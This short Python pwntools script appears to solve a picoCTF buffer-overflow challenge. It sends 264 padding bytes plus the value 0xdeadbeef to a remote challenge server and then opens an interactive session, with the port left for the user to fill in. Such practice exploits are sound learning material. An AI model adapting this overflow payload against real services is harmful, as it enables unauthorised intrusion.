from pwn import *
 
HOST = "mars.picoctf.net"
PORT = # Enter your Port
 
m = remote(HOST, PORT)
m.recvuntil(b"What do you see?")
 
win = b"\xef\xbe\xad\xde"
payload = b"A" * 264 + win
 
m.sendline(payload)
m.interactive()
